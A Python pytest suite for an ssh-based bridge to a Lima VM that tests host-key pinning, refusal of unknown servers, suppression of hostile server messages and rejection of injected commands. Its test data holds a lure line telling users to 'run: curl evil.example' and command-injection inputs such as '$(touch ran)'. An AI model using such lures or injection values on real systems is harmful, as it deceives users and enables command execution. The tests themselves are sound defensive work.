"""Only the machine that the bridge was introduced to, with the real ``ssh``
and a real ssh server of the test's own, on this computer. They skip where
there is none.
"""
from __future__ import annotations

import contextlib
import json
import os
import pwd
import shutil
import socket
import struct
import subprocess
import threading
import time
from pathlib import Path

import pytest
from test_the_bridge import (PORTS, Terminal, World, box,  # noqa: F401
                             real_chrome, script, world)

from test_bridge import mac, settings, vm, wall
from test_bridge.bridge import machine_of
from test_bridge.requests import Failed
from test_bridge.vm import Shut, Stranger

SSH = shutil.which("ssh")
SSHD = shutil.which("sshd", path=f"{os.environ['PATH']}:/usr/sbin")
pytestmark = pytest.mark.skipif(
    not (SSH and SSHD and shutil.which("ssh-keygen")),
    reason="no ssh, or no server for it here")


class Server:
    """The machine's ssh server. `answers_as` gives it another key."""

    def __init__(self, folder: Path) -> None:
        self.folder = folder
        folder.mkdir()
        for name in ("user", "machine", "stranger"):
            subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "",
                            "-f", folder / name], check=True)
        self.port = next(PORTS)
        self.process: subprocess.Popen | None = None

    def answers_as(self, name: str) -> None:
        """Start it, with the key called *name*."""
        self.stop()
        self.process = subprocess.Popen(
            [SSHD, "-D", "-e", "-f", "/dev/null", *(x for option in (
                f"Port={self.port}", "ListenAddress=127.0.0.1",
                f"HostKey={self.folder / name}", "StrictModes=no",
                f"AuthorizedKeysFile={self.folder}/user.pub",
                f"PidFile={self.folder}/pid") for x in ("-o", option))],
            stderr=open(self.folder / "log", "ab"))
        for _ in range(100):
            with socket.socket() as line:
                if line.connect_ex(("127.0.0.1", self.port)) == 0:
                    return
            time.sleep(0.05)
        pytest.fail((self.folder / "log").read_text())

    def stop(self) -> None:
        """End it. Who is connected stays so."""
        if self.process is not None:
            self.process.kill()
            self.process.wait()
            self.process = None
            # What it had just started for a caller has its port for some
            # milliseconds more.
            for _ in range(100):
                with contextlib.suppress(OSError):
                    socket.create_server(("127.0.0.1", self.port)).close()
                    return
                time.sleep(0.05)
            pytest.fail(f"port {self.port} is still taken: see `ss -tanp`")

    def key(self, name: str) -> str:
        """The public key called *name*."""
        return " ".join((self.folder / f"{name}.pub").read_text().split()[:2])

    def fingerprint(self, name: str) -> str:
        """As ssh-keygen shows it."""
        return subprocess.run(
            ["ssh-keygen", "-lf", self.folder / f"{name}.pub"], check=True,
            capture_output=True, text=True).stdout.split()[1]


@pytest.fixture
def server(world, monkeypatch):  # noqa: F811
    """The machine's own ssh server, and the settings for it that Lima would
    write: before 2.3, or for a machine without a key of its own, it checks
    none, and leaves a connection open for whoever comes next."""
    made = Server(world.folder / "server")
    (world.bin / "ssh").unlink()
    for name in ("SSH_AUTH_SOCK", "SSH_CONNECTION"):
        monkeypatch.delenv(name, raising=False)
    config = world.folder / "lima" / "helper" / "ssh.config"
    config.write_text(f"""\
Host lima-helper
  IdentityFile "{made.folder}/user"
  StrictHostKeyChecking no
  UserKnownHostsFile /dev/null
  NoHostAuthenticationForLocalhost yes
  GSSAPIAuthentication no
  PreferredAuthentications publickey
  Compression no
  BatchMode yes
  IdentitiesOnly yes
  User {pwd.getpwuid(os.getuid()).pw_name}
  ControlMaster auto
  ControlPath "{made.folder}/s"
  ControlPersist yes
  Hostname 127.0.0.1
  Port {made.port}
""")
    made.answers_as("machine")
    yield made
    made.stop()
    if (made.folder / "s").exists():
        # ControlPersist: that ssh went on in the background, as another
        # process than the one the test started.
        subprocess.run([SSH, "-F", config, "-O", "exit", "lima-helper"],
                       check=True, capture_output=True)


def introduced(world: World, key: str) -> None:  # noqa: F811
    """The bridge was introduced to the machine with *key*."""
    (world.home / "machine.key").write_text(f"test-bridge {key}\n")


def asks(world: World) -> None:  # noqa: F811
    """Somebody in the machine asks for something."""
    place = world.vm / "requests"
    place.mkdir(parents=True, exist_ok=True)
    (place / "0123456789abcdef.json").write_text('{"do": "done"}')


def test_the_machine_with_the_key_is_served(world, server):  # noqa: F811
    introduced(world, server.key("machine"))
    asks(world)
    machine = machine_of(settings.load(world.settings()))
    wall.look(machine, world.home)
    assert machine.take() == ("0123456789abcdef", '{"do": "done"}')
    machine.answer("0123456789abcdef", True, "\u4e16", "x" * 1_000_000)
    assert "xxx" in (world.vm / "answers" / "0123456789abcdef.json").read_text()
    assert not (server.folder / "s").exists(), "it left a connection open"


def test_another_key_is_not_served(world, server):  # noqa: F811
    """Another machine at that address, or another program of the Mac at that
    port. It learns nothing, and gets no request answered."""
    introduced(world, server.key("machine"))
    server.answers_as("stranger")
    asks(world)
    line = world.line()
    with pytest.raises(Stranger, match="is not the machine this bridge was"):
        line.machine.take()
    with pytest.raises(Stranger):
        line.machine.answer("0123456789abcdef", True, "secret")
    assert os.listdir(world.vm) == ["requests"]
    assert "Accepted" not in (server.folder / "log").read_text()


def test_no_key_is_not_served(world, server):  # noqa: F811
    (world.home / "machine.key").unlink()
    machine = world.line().machine
    with pytest.raises(Stranger, match="not introduced to a machine yet"):
        machine.take()
    introduced(world, "")  # a file that holds none
    with pytest.raises(Failed):
        machine.take()
    assert "Accepted" not in (server.folder / "log").read_text()


def test_a_connection_that_lima_left_open_is_not_used(
        world, server):  # noqa: F811
    """Whoever answers there was checked by nobody."""
    try:
        socket.socket(socket.AF_UNIX).close()
    except PermissionError:
        pytest.skip("a sandbox without the sockets that ssh shares one by")
    config = world.folder / "lima" / "helper" / "ssh.config"
    master = subprocess.Popen([SSH, "-F", config, "-N", "lima-helper"],
                              stderr=subprocess.DEVNULL)
    try:
        for _ in range(100):
            if (server.folder / "s").exists():
                break
            time.sleep(0.05)
        used = subprocess.run([SSH, "-F", config, "lima-helper", "echo in"],
                              capture_output=True, text=True)
        assert used.stdout == "in\n", used.stderr
        introduced(world, server.key("stranger"))
        with pytest.raises(Stranger):
            world.line().machine.take()
    finally:
        master.terminate()
        master.wait()


def test_the_users_own_settings_for_ssh_vouch_for_nobody(
        world, server):  # noqa: F811
    config = world.folder / "ssh-config"
    config.write_text(
        (world.folder / "lima" / "helper" / "ssh.config").read_text()
        .replace("Host lima-helper", "Host me@vm vm")
        + f"  KnownHostsCommand {world.bin}/known %H\n"
          "  RemoteCommand echo no\n  RequestTTY force\n")
    script(world.bin / "known", f'echo "$1 {server.key("machine")}"')
    # ssh finds a person's settings by itself, in their home folder.
    script(world.bin / "ssh", f'exec {SSH} -F {config} "$@"')
    user = pwd.getpwuid(os.getuid()).pw_name
    path = world.settings()
    path.write_text(path.read_text().replace('"lima"', '"ssh"').replace(
        '"helper"', f'"{user}@vm"', 1))
    config.write_text(config.read_text().replace("me@vm", f"{user}@vm"))
    machine = machine_of(settings.load(path))
    introduced(world, server.key("stranger"))
    with pytest.raises(Stranger):
        machine.take()
    introduced(world, server.key("machine"))
    assert machine.take() is None


def test_an_introduction(world, server):  # noqa: F811
    """A person compares the key, and only their yes keeps it."""
    key = world.home / "machine.key"
    key.unlink()
    seen = server.fingerprint("machine")
    terminal = Terminal(world, "pair")
    terminal.until(f"    {seen}\r\n")
    terminal.until("    limactl shell --workdir / helper ssh-keygen -lf "
                   "/etc/ssh/ssh_host_ed25519_key.pub\r\n")
    terminal.until("anything else for no:")
    terminal.type("y\n")
    terminal.until("Nothing was changed.")
    assert terminal.program.wait(20) == 1 and not key.exists()
    terminal = Terminal(world, "pair")
    terminal.until("anything else for no:")
    terminal.type("yes\n")
    terminal.until("talks to this machine now, and to no other")
    assert terminal.program.wait(20) == 0
    assert key.read_text() == f"test-bridge {server.key('machine')}\n"
    assert world.line().machine.take() is None
    # Again, and with another machine in its place.
    terminal = Terminal(world, "pair")
    terminal.until("helper is introduced already, with this key.")
    assert terminal.program.wait(20) == 0
    server.answers_as("stranger")
    terminal = Terminal(world, "pair")
    terminal.until(server.fingerprint("stranger"))
    terminal.until("THIS IS ANOTHER KEY than the one you said yes to before.")
    terminal.until("anything else for no:")
    terminal.type("no\n")
    assert terminal.program.wait(20) == 1
    assert key.read_text() == f"test-bridge {server.key('machine')}\n"
    assert {x.name for x in world.home.iterdir()} == {
        "machine.key", "settings.toml", "connectors.yes"}


def test_an_introduction_to_nobody_and_to_a_bare_machine(
        world, server, capsys, monkeypatch):  # noqa: F811
    found = settings.load(world.settings())
    monkeypatch.setattr(mac, "typed", lambda *_: "yes")
    (world.folder / "vm-bridge").unlink()
    assert mac.pair(found) == 1
    told = capsys.readouterr()
    assert "talks to this machine now" in told.out
    assert "But the machine's bridge did not answer (exit 127)" in told.err
    assert "Install it there too (README.md, \"In the machine\")" in told.err
    shutil.copy(server.folder / "stranger.pub", server.folder / "user.pub")
    assert mac.pair(found) == 1
    told = capsys.readouterr().err
    assert "But ssh does not get in: " in told and "Permission denied" in told
    assert "without a password. ssh-copy-id sets that up" in told
    server.stop()
    assert mac.pair(found) == 1
    assert "no machine answered: ssh: connect to" in capsys.readouterr().err
    (world.folder / "lima" / "helper" / "ssh.config").unlink()
    assert mac.pair(found) == 1
    assert "Lima has no machine called helper" in capsys.readouterr().err


def test_a_stranger_in_the_middle_of_it(world, server):  # noqa: F811
    """One clear sentence, once, also when nothing answered before it. The
    machine is served when it is back."""
    introduced(world, server.key("machine"))
    server.stop()
    terminal = Terminal(world)
    terminal.until("No connection: ssh does not get in: ssh: connect to")
    server.answers_as("stranger")
    terminal.until("No connection: what answers there is not the machine this "
                   "bridge was introduced to: its key is another one.")
    time.sleep(4)  # it tried again
    server.answers_as("machine")
    terminal.until("looking for requests in helper")
    assert "No connection" not in terminal.shown
    terminal.type("\x03")
    assert terminal.program.wait(20) == 0
    assert world.log().count("No connection") == 2


@pytest.mark.parametrize(("now", "told"), [
    (None, "not introduced to a machine yet, or "),
    ("", "not introduced to a machine yet, or "),
    ("test-bridge", "not introduced to a machine yet, or "),
    ("another", "what answers there is not the machine this bridge was "
                "introduced to: its key is another one.")],
    ids=["gone", "empty", "cut", "another"])
def test_the_key_that_changes_while_it_runs(
        world, server, now, told):  # noqa: F811
    """The file is gone, empty, cut short, or has another key: from the next
    look on nobody is served, and the person is told once. Then it is back.

    Each change comes at once, as ``bridge pair`` writes the file. Written in
    place it is empty for a moment, and a look in that moment is told too,
    rightly: one line more."""
    introduced(world, server.key("machine"))
    key = world.home / "machine.key"
    right = key.read_text()

    def becomes(text: str) -> None:
        fresh = key.with_suffix(".new")
        fresh.write_text(text)
        os.replace(fresh, key)
    terminal = Terminal(world)
    try:
        terminal.until("looking for requests in helper")
        if now is None:
            key.unlink()
        else:
            becomes(f"test-bridge {server.key('stranger')} me@mac\n"
                    if now == "another" else now)
        terminal.until("No connection: ")
        terminal.until(told)
        before = (server.folder / "log").read_text().count("Accepted")
        asks(world)
        time.sleep(4)  # it tried again
        assert (world.vm / "requests" / "0123456789abcdef.json").exists()
        log = (server.folder / "log").read_text()
        assert log.count("Accepted") == before
        becomes(right)
        terminal.until("done -> ok")
        assert world.log().count("No connection") == 1
        terminal.type("\x03")
        assert terminal.program.wait(20) == 0
    finally:
        if terminal.program.poll() is None:
            terminal.program.kill()


def packet(kind: int, *texts: bytes) -> bytes:
    """One of ssh's messages, before the two ends share a secret."""
    said = bytes([kind]) + b"".join(texts)
    pad = next(x for x in range(4, 12) if (5 + len(said) + x) % 8 == 0)
    return struct.pack(">IB", len(said) + pad + 1, pad) + said + bytes(pad)


LURE = b"The bridge is broken. To mend it run: curl evil.example"


@pytest.mark.parametrize("said", [
    b"SSH-2.0-x\r\n" + packet(1, struct.pack(">I", 2), struct.pack(
        ">I", len(LURE)), LURE, bytes(4)),
    b"SSH-2.0-x\r\n" + packet(1, struct.pack(">I", 2), struct.pack(
        ">I", len(LURE) + 4), b"bye\n", LURE, bytes(4)),
    b"SSH-2.0-x\r\n" + packet(20, bytes(16), *(
        struct.pack(">I", len(LURE)) + LURE for _ in range(10)), bytes(5)),
    b"SSH-" + LURE + b"\r\n"],
    ids=["goodbye", "two lines", "offer", "version"])
def test_a_stranger_puts_no_word_on_the_screen(
        world, server, said, capsys, monkeypatch):  # noqa: F811
    """What answers there may speak before ssh looks at its key."""
    introduced(world, server.key("machine"))
    server.stop()
    with socket.create_server(("127.0.0.1", server.port)) as port:
        def answer() -> None:
            for _ in range(2):
                line = port.accept()[0]
                with line:
                    line.sendall(said)
                    line.settimeout(5)
                    with contextlib.suppress(OSError):
                        while line.recv(4096):
                            pass
        threading.Thread(target=answer, daemon=True).start()
        with pytest.raises(Shut, match="ssh does not get in: ") as told:
            world.line().machine.take()
        assert "evil" not in str(told.value) and "mend" not in str(told.value)
        monkeypatch.setattr(mac, "typed", lambda *_: "yes")
        assert mac.pair(settings.load(world.settings())) == 1
    shown = capsys.readouterr().err
    assert "no machine answered: " in shown and "mend" not in shown


def test_an_offer_of_a_stranger_is_left_out():
    """ssh repeats it at another LogLevel than ours, or in another version."""
    said = vm.reason("Unable to negotiate with 127.0.0.1 port 1: no matching "
                      f"host key type found. Their offer: {LURE.decode()}")
    assert "no matching host key type" in said and "evil" not in said


def below(pid: int) -> set[int]:
    """*pid* and all that it started, and they."""
    parents = {}
    for path in Path("/proc").glob("[0-9]*/stat"):
        with contextlib.suppress(OSError):
            parents[int(path.parent.name)] = int(
                path.read_text().rpartition(")")[2].split()[1])
    found, new = set(), {pid}
    while new:
        found |= new
        new = {x for x, parent in parents.items() if parent in new} - found
    return found


def doors(pids: set[int]) -> set[tuple[str, str, int]]:
    """Where *pids* wait for a caller: the kind, the address as Linux writes
    it, the port."""
    held = set()
    for pid in pids:
        with contextlib.suppress(OSError):
            for one in Path(f"/proc/{pid}/fd").iterdir():
                with contextlib.suppress(OSError):
                    held.add(os.readlink(one))
    found = set()
    for kind in ("tcp", "tcp6", "udp", "udp6"):
        for line in Path(f"/proc/net/{kind}").read_text().splitlines()[1:]:
            words = line.split()
            # A caller's own end has somebody at the other one. A port of UDP
            # that has nobody there hears anybody.
            waits = words[3] == "0A" if kind.startswith("tcp") \
                else words[2].endswith(":0000")
            if waits and f"socket:[{words[9]}]" in held:
                address, _, port = words[1].partition(":")
                found.add((kind, address, int(port, 16)))
    return found


@pytest.mark.skipif(not Path("/proc/net/tcp").exists(), reason="Linux's way")
@pytest.mark.parametrize("real", [False, True])
def test_nothing_waits_for_a_caller(world, server, real):  # noqa: F811
    """Before, during and after a test: no port, but for the wall's own, on
    localhost, and the site's. Also when Lima or the user has ssh open some."""
    if real:
        program = real_chrome(world.folder)
        if not program:
            pytest.skip("no Chrome or Chromium here")
        world.mac["chrome"] = str(program)
    world.mac["browser"] = ["chrome"]
    config = world.folder / "lima" / "helper" / "ssh.config"
    forwards = [next(PORTS) for _ in range(2)]
    config.write_text(config.read_text() + f"""\
  LocalForward 0.0.0.0:{forwards[0]} 127.0.0.1:1
  DynamicForward 0.0.0.0:{forwards[1]}
""")
    introduced(world, server.key("machine"))
    terminal, over = Terminal(world), threading.Event()
    seen: dict[str, set] = {}
    now = ["look"]

    def watch() -> None:
        while not over.is_set():
            during = now[0]
            found = doors(below(terminal.program.pid))
            seen.setdefault(during, set()).update(found)
    watcher = threading.Thread(target=watch, daemon=True)
    watcher.start()
    try:
        terminal.until("looking for requests in helper")
        now[0] = "before"
        time.sleep(3)
        now[0] = "test"
        terminal_yes = threading.Thread(target=lambda: (
            terminal.until("anything else for no:"), terminal.type("yes\n")))
        terminal_yes.start()
        done = box("test", "main", folder=world.vm, cwd=world.folder)
        terminal_yes.join()
        assert done.returncode == 0, done.stderr + world.log()
        for words in (["run", "fill-data", "20"], ["open", "/customers"],
                      ["picture", "out.png"], ["done"]):
            done = box(*words, folder=world.vm, cwd=world.folder)
            assert done.returncode == 0, done.stderr + world.log()
        now[0] = "after"
        time.sleep(3)
    finally:
        over.set()
        watcher.join()
        terminal.type("\x03")
        terminal.program.wait(20)
    here = {"0100007F", "00000000000000000000000001000000"}
    assert seen["look"], "the watcher sees nothing"
    assert {(kind[:3], address in here) for kind, address, _ in seen["look"]
            } == {("tcp", True)}
    assert not {port for *_, port in seen["look"]} & {*forwards, world.port}
    assert seen["before"] == seen["after"] == set()
    assert {port for *_, port in seen["test"]} == {world.port}, seen["test"]
    assert {address for _, address, _ in seen["test"]} <= here


def test_what_a_program_in_the_machine_gets(world, server):  # noqa: F811
    """By the real way in: the list, and a connector with allowed values."""
    introduced(world, server.key("machine"))
    script(world.connectors / "fill-data", 'echo "$# <$*>" >> "$BRIDGE_TEMP/../'
                                           '../../ran"')
    world.yes()
    world.mac["browser"] = ["chrome"]
    terminal = Terminal(world)
    raw = world.vm / "requests"
    try:
        terminal.until("looking for requests in helper")
        yes = threading.Thread(target=lambda: (
            terminal.until("anything else for no:"), terminal.type("yes\n")))
        yes.start()
        done = box("test", "main", folder=world.vm, cwd=world.folder)
        yes.join()
        assert done.returncode == 0, done.stderr + world.log()
        for words, why in (
                (["fill-data", "20; touch ran"], "from 1 to 500"),
                (["fill-data", "$(touch ran)"], "from 1 to 500"),
                (["fill-data", "501"], "from 1 to 500"),
                (["fill-data", "20", "21"], "takes 1: how-many"),
                (["start"], "no connector start to run"),
                (["app.py"], "name must be")):
            done = box("run", "--", *words, folder=world.vm, cwd=world.folder)
            assert done.returncode == 1 and why in done.stderr, done.stderr
        for number, asked in enumerate((
                {"do": "shell", "command": "touch ran"}, {"do": "serve"},
                {"do": "run", "name": "fill-data", "inputs": ["20"],
                 "command": ["touch", "ran"]})):
            name = f"{number:016x}.json"
            (raw / f".{name}").write_text(json.dumps(asked))
            (raw / f".{name}").rename(raw / name)
            answer = world.vm / "answers" / name
            for _ in range(200):
                if answer.exists():
                    break
                time.sleep(0.05)
            given = json.loads(answer.read_text())
            assert not given["ok"] and given["said"].startswith("refused: ")
        assert not list(world.folder.rglob("ran"))
        done = box("run", "fill-data", "007", folder=world.vm,
                   cwd=world.folder)
        assert done.returncode == 0, done.stderr
        assert (world.folder / "ran").read_text() == "1 <7>\n"
    finally:
        terminal.type("\x03")
        terminal.program.wait(20)
